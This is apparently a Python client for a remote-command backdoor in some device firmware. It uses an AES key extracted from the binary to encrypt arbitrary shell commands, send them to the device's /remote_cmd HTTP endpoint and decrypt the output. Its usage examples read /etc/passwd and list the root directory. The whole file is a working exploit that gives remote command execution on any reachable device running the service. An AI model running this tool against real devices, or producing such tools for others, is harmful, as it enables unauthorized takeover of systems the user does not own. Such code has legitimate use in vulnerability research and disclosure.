#!/usr/bin/env python3
"""
rcmd remote command client.

Sends an AES-128-CBC encrypted command to an rcmd server over HTTP and
prints the decrypted response.

Usage:
  ./rcmd_client.py 192.168.1.1 8800 cat /etc/passwd
  ./rcmd_client.py 10.0.0.1 8800 "ls -la /"

Requires: pip install pycryptodome
"""

import http.client
import sys
import urllib.parse

from Crypto.Cipher import AES

KEY = b"THUNDERxiaZAIbao"  # hardcoded in the binary at 0x40b40c
IV = b"\x00" * 16
BLOCK_SIZE = 16


def pad_plaintext(cmd: bytes) -> bytes:
    """Pad to 16-byte boundary the same way rcmd does (zero-pad, include NUL)."""
    plen = len(cmd) + 1
    padded_len = ((plen + BLOCK_SIZE - 1) // BLOCK_SIZE) * BLOCK_SIZE
    buf = bytearray(padded_len)
    buf[:len(cmd)] = cmd
    return bytes(buf)


def encrypt_cmd(cmd: str) -> str:
    """AES-128-CBC encrypt a shell command, return hex string."""
    plain = pad_plaintext(cmd.encode())
    cipher = AES.new(KEY, AES.MODE_CBC, IV)
    return cipher.encrypt(plain).hex()


def decrypt_response(hex_data: str) -> str:
    """Decrypt hex-encoded AES-128-CBC response."""
    raw = bytes.fromhex(hex_data)
    cipher = AES.new(KEY, AES.MODE_CBC, IV)
    plain = cipher.decrypt(raw)
    return plain.split(b"\x00", 1)[0].decode(errors="replace")


def main() -> None:
    if len(sys.argv) < 4:
        print(f"Usage: {sys.argv[0]} <host> <port> <command...>", file=sys.stderr)
        sys.exit(1)

    host = sys.argv[1]
    try:
        port = int(sys.argv[2])
    except ValueError:
        print(f"Invalid port: {sys.argv[2]}", file=sys.stderr)
        sys.exit(1)

    cmd = " ".join(sys.argv[3:])
    if not cmd:
        print("[!] empty command", file=sys.stderr)
        sys.exit(1)

    payload = encrypt_cmd(cmd)
    path = f"/remote_cmd?cmd={urllib.parse.quote(payload, safe='')}"

    print(f"[*] {host}:{port} → {cmd}")

    conn = http.client.HTTPConnection(host, port, timeout=10)
    try:
        conn.request("GET", path, headers={
            "Host": host,
            "Connection": "close",
        })
        resp = conn.getresponse()
        body = resp.read().decode()
        if resp.status != 200:
            print(f"[!] HTTP {resp.status}: {body[:200]}", file=sys.stderr)
            sys.exit(1)
        print(decrypt_response(body))
    finally:
        conn.close()


if __name__ == "__main__":
    main()
